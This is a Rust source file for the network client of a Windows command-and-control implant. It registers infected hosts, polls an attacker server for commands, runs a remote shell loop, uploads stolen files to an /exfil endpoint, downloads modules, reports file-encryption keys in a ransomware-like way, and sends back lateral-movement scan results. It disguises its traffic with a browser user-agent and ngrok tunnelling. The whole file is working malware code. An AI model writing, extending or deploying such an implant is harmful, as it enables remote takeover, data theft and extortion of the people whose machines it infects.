use serde::{Deserialize, Serialize};
use std::sync::Mutex;
use windows_sys::Win32::Networking::WinHttp::*;
use windows_sys::Win32::Foundation::*;
use std::ptr::null;
use base64::{Engine as _, engine::general_purpose};

use crate::config;

#[derive(Serialize)]
pub struct RegisterPayload {
    pub id: String,
    pub os: String,
    pub hostname: String,
    pub integrity: String,
}

#[derive(Deserialize, Debug)]
pub struct RegisterResponse {
    pub status: String,
    pub agent_id: String,
    pub public_key: String,
}

#[derive(Deserialize, Debug, Clone)]
pub struct CommandItem {
    #[serde(rename = "type")]
    pub cmd_type: String,
    pub args: String,
}

pub struct C2Client {
    pub base_url: String,
    pub c2_public_key: Mutex<Option<String>>,
}

impl C2Client {
    pub fn new() -> Self {
        C2Client {
            base_url: config::C2_URL.trim_end_matches('/').to_string(),
            c2_public_key: Mutex::new(None),
        }
    }

    pub fn with_url(url: &str) -> Self {
        C2Client {
            base_url: url.trim_end_matches('/').to_string(),
            c2_public_key: Mutex::new(None),
        }
    }

    pub fn register(&self, id: &str, os_name: &str, hostname: &str, integrity: &str) -> Result<RegisterResponse, String> {
        let payload = RegisterPayload {
            id: id.to_string(),
            os: os_name.to_string(),
            hostname: hostname.to_string(),
            integrity: integrity.to_string(),
        };

        let json_data = serde_json::to_string(&payload).map_err(|e| e.to_string())?;
        let response = self.request("POST", "/register", Some(json_data), None)?;
        
        serde_json::from_str::<RegisterResponse>(&response).map_err(|e| {
            let err = format!("Failed to parse register response: {}. Body: {}", e, response);
            crate::trace(&err);
            err
        })
    }

    pub fn checkin(&self, id: &str) -> Result<Vec<CommandItem>, String> {
        let payload = serde_json::json!({ "id": id });
        let json_data = serde_json::to_string(&payload).unwrap();
        let response = self.request("POST", "/checkin", Some(json_data), None)?;
        
        serde_json::from_str::<Vec<CommandItem>>(&response).map_err(|e| format!("Checkin parse failed: {}", e))
    }

    pub fn shell_get_cmd(&self, agent_id: &str) -> Result<String, String> {
        let path = format!("/shell/cmd?agent={}", agent_id);
        let response = self.request("GET", &path, None, None)?;
        let body: serde_json::Value = serde_json::from_str(&response).map_err(|e| e.to_string())?;
        Ok(body["cmd"].as_str().unwrap_or("").to_string())
    }

    pub fn shell_put_output(&self, agent_id: &str, data: &str) -> Result<(), String> {
        let payload = serde_json::json!({
            "agent": agent_id,
            "data": data,
        });
        let json_data = serde_json::to_string(&payload).unwrap();
        let _ = self.request("POST", "/shell/output", Some(json_data), None)?;
        Ok(())
    }

    pub fn download_offering(&self, name: &str) -> Result<Vec<u8>, String> {
        // Fix #2: /offerings/ is no longer a public FileServer.
        // Agent uses authenticated /upload/{name} endpoint instead.
        let path = format!("/upload/{}", name);
        let resp_b64 = self.request("GET", &path, None, None)?;
        general_purpose::STANDARD
            .decode(resp_b64.trim())
            .map_err(|e| format!("base64 decode failed: {}", e))
    }

    pub fn exfil_file(&self, agent_id: &str, filename: &str, data: Vec<u8>, md5_hash: &str) -> Result<(), String> {
        // Simple multipart implementation for WinHTTP
        let boundary = "----KK-Boundary-7x";
        let mut body = Vec::new();

        // Agent ID field
        body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
        body.extend_from_slice(b"Content-Disposition: form-data; name=\"agent\"\r\n\r\n");
        body.extend_from_slice(agent_id.as_bytes());
        body.extend_from_slice(b"\r\n");

        // Hash field
        body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
        body.extend_from_slice(b"Content-Disposition: form-data; name=\"hash\"\r\n\r\n");
        body.extend_from_slice(md5_hash.as_bytes());
        body.extend_from_slice(b"\r\n");

        // File field
        body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
        body.extend_from_slice(format!("Content-Disposition: form-data; name=\"file\"; filename=\"{}\"\r\n", filename).as_bytes());
        body.extend_from_slice(b"Content-Type: application/octet-stream\r\n\r\n");
        body.extend_from_slice(&data);
        body.extend_from_slice(b"\r\n");

        // End boundary
        body.extend_from_slice(format!("--{}--\r\n", boundary).as_bytes());

        let content_type = format!("Content-Type: multipart/form-data; boundary={}\r\n", boundary);
        let _ = self.request_raw("POST", "/exfil", &body, Some(&content_type))?;
        Ok(())
    }

    pub fn download_file(&self, remote_name: &str, local_path: &str) -> Result<(), String> {
        // Fix #2: hits /upload/{name} instead of /offerings/{name}
        let path = format!("/upload/{}", remote_name);
        let resp_b64 = self.request("GET", &path, None, None)?;
        let bytes = general_purpose::STANDARD
            .decode(resp_b64.trim())
            .map_err(|e| format!("base64 decode: {}", e))?;
        std::fs::write(local_path, bytes).map_err(|e| e.to_string())
    }

    pub fn download_module(&self, name: &str) -> Result<Vec<u8>, String> {
        let path = format!("/admin/module/{}", name);
        self.request_raw("GET", &path, &[], None)
    }

    pub fn send_encrypt_result(&self, agent_id: &str, path: &str, enc_key_b64: &str) -> Result<(), String> {
        let payload = serde_json::json!({
            "agent": agent_id,
            "path": path,
            "enc_key": enc_key_b64,
        });
        let json_data = serde_json::to_string(&payload).unwrap();
        let _ = self.request("POST", "/encrypt/result", Some(json_data), None)?;
        Ok(())
    }

    pub fn send_pivot_result(&self, agent_id: &str, subnet: &str, results: Vec<String>) -> Result<(), String> {
        let payload = serde_json::json!({
            "agent": agent_id,
            "subnet": subnet,
            "results": results,
        });
        let json_data = serde_json::to_string(&payload).unwrap();
        let _ = self.request("POST", "/pivot/result", Some(json_data), None)?;
        Ok(())
    }

    fn request(&self, method: &str, path: &str, body: Option<String>, headers: Option<&str>) -> Result<String, String> {
        let body_bytes = body.as_ref().map(|s| s.as_bytes()).unwrap_or(&[]);
        let resp_bytes = self.request_raw(method, path, body_bytes, headers)?;
        Ok(String::from_utf8_lossy(&resp_bytes).to_string())
    }

    pub fn request_raw(&self, method: &str, path: &str, body: &[u8], extra_headers: Option<&str>) -> Result<Vec<u8>, String> {
        unsafe {
            let (hostname_str, host, port, use_ssl) = self.parse_url()?;
            
            let ua_str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36\0";
            let mut ua_utf16: Vec<u16> = ua_str.encode_utf16().collect();
            let h_session = WinHttpOpen(ua_utf16.as_ptr() as _, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null(), null(), 0);
            if h_session.is_null() { return Err("WinHttpOpen failed".to_string()); }

            let h_connect = WinHttpConnect(h_session, host.as_ptr() as _, port as u16, 0);
            if h_connect.is_null() {
                WinHttpCloseHandle(h_session);
                return Err("WinHttpConnect failed".to_string());
            }

            let mut flags = if use_ssl { WINHTTP_FLAG_SECURE } else { 0 };
            
            let mut path_utf16: Vec<u16> = path.encode_utf16().collect();
            path_utf16.push(0);
            let mut method_utf16: Vec<u16> = method.encode_utf16().collect();
            method_utf16.push(0);

            let h_request = WinHttpOpenRequest(h_connect, method_utf16.as_ptr() as _, path_utf16.as_ptr() as _, null(), null(), null(), flags);
            if h_request.is_null() {
                let err = format!("WinHttpOpenRequest failed: {}", GetLastError());
                WinHttpCloseHandle(h_connect);
                WinHttpCloseHandle(h_session);
                return Err(err);
            }

            // Fix #5: Only ignore SSL errors in debug builds or when lab-mode feature is enabled.
            // Production builds enforce certificate validation.
            #[cfg(any(debug_assertions, feature = "lab-mode"))]
            if use_ssl {
                let options = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
                WinHttpSetOption(h_request, WINHTTP_OPTION_SECURITY_FLAGS, &options as *const _ as _, std::mem::size_of::<u32>() as u32);
            }

            // Long Polling: Set receive timeout to 60 seconds (Server waits 30s)
            let timeout: u32 = 60000;
            WinHttpSetOption(h_request, WINHTTP_OPTION_RECEIVE_TIMEOUT, &timeout as *const _ as _, std::mem::size_of::<u32>() as u32);

            // 1. Surgically REPLACE/ADD the Host header to satisfy ngrok routing
            let host_header_str = format!("Host: {}\r\n\0", hostname_str);
            let host_header = host_header_str.encode_utf16().collect::<Vec<u16>>();
            let _ = WinHttpAddRequestHeaders(h_request, host_header.as_ptr() as _, u32::MAX, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

            // 2. Add other required skip-warning headers
            let skip_headers_str = "ngrok-skip-browser-warning: 1\r\nlocaltonet-skip-warning: true\r\n\0";
            let skip_headers = skip_headers_str.encode_utf16().collect::<Vec<u16>>();
            let _ = WinHttpAddRequestHeaders(h_request, skip_headers.as_ptr() as _, u32::MAX, WINHTTP_ADDREQ_FLAG_ADD);

            // Fix #1: Add agent authentication token header
            let agent_token = config::AGENT_TOKEN;
            if !agent_token.starts_with("{{") {
                let tok_str = format!("KK-Agent-Token: {}\r\n\0", agent_token);
                let tok_hdr = tok_str.encode_utf16().collect::<Vec<u16>>();
                let _ = WinHttpAddRequestHeaders(h_request, tok_hdr.as_ptr() as _, u32::MAX, WINHTTP_ADDREQ_FLAG_ADD);
            }

            // Extra Headers (Content-Type etc)
            if let Some(h) = extra_headers {
                let mut h_utf16: Vec<u16> = h.encode_utf16().collect();
                h_utf16.push(0);
                WinHttpAddRequestHeaders(h_request, h_utf16.as_ptr() as _, u32::MAX, WINHTTP_ADDREQ_FLAG_ADD);
            } else if method == "POST" {
                let ct = "Content-Type: application/json\r\n\0".encode_utf16().collect::<Vec<u16>>();
                WinHttpAddRequestHeaders(h_request, ct.as_ptr() as _, u32::MAX, WINHTTP_ADDREQ_FLAG_ADD);
            }

            let sent = WinHttpSendRequest(h_request, std::ptr::null(), 0, body.as_ptr() as _, body.len() as u32, body.len() as u32, 0);
            if sent == 0 {
                let err = format!("WinHttpSendRequest failed: {}", GetLastError());
                crate::trace(&err);
                self.cleanup(h_request, h_connect, h_session);
                return Err(err);
            }

            if WinHttpReceiveResponse(h_request, std::ptr::null_mut()) == 0 {
                self.cleanup(h_request, h_connect, h_session);
                return Err("WinHttpReceiveResponse failed".to_string());
            }

            let mut response = Vec::new();
            let mut bytes_available = 0;
            loop {
                if WinHttpQueryDataAvailable(h_request, &mut bytes_available) == 0 { break; }
                if bytes_available == 0 { break; }

                let mut buffer = vec![0u8; bytes_available as usize];
                let mut bytes_read = 0;
                if WinHttpReadData(h_request, buffer.as_mut_ptr() as _, bytes_available, &mut bytes_read) == 0 { break; }
                response.extend_from_slice(&buffer[..bytes_read as usize]);
            }

            self.cleanup(h_request, h_connect, h_session);
            Ok(response)
        }
    }

    unsafe fn cleanup(&self, h_req: *mut std::ffi::c_void, h_conn: *mut std::ffi::c_void, h_sess: *mut std::ffi::c_void) {
        WinHttpCloseHandle(h_req);
        WinHttpCloseHandle(h_conn);
        WinHttpCloseHandle(h_sess);
    }

    fn parse_url(&self) -> Result<(String, Vec<u16>, u32, bool), String> {
        let url = &self.base_url;
        let use_ssl = url.starts_with("https");
        let remain = if use_ssl { &url[8..] } else if url.starts_with("http") { &url[7..] } else { url };
        
        let (host, _path) = match remain.find('/') {
            Some(i) => (&remain[..i], &remain[i..]),
            None => (remain, ""),
        };

        let (hostname, port) = match host.find(':') {
            Some(i) => {
                let p = host[i+1..].parse::<u32>().map_err(|_| "Invalid port")?;
                (&host[..i], p)
            },
            None => (host, if use_ssl { 443 } else { 80 }),
        };

        let mut host_utf16: Vec<u16> = hostname.encode_utf16().collect();
        host_utf16.push(0);
        Ok((hostname.to_string(), host_utf16, port, use_ssl))
    }
}
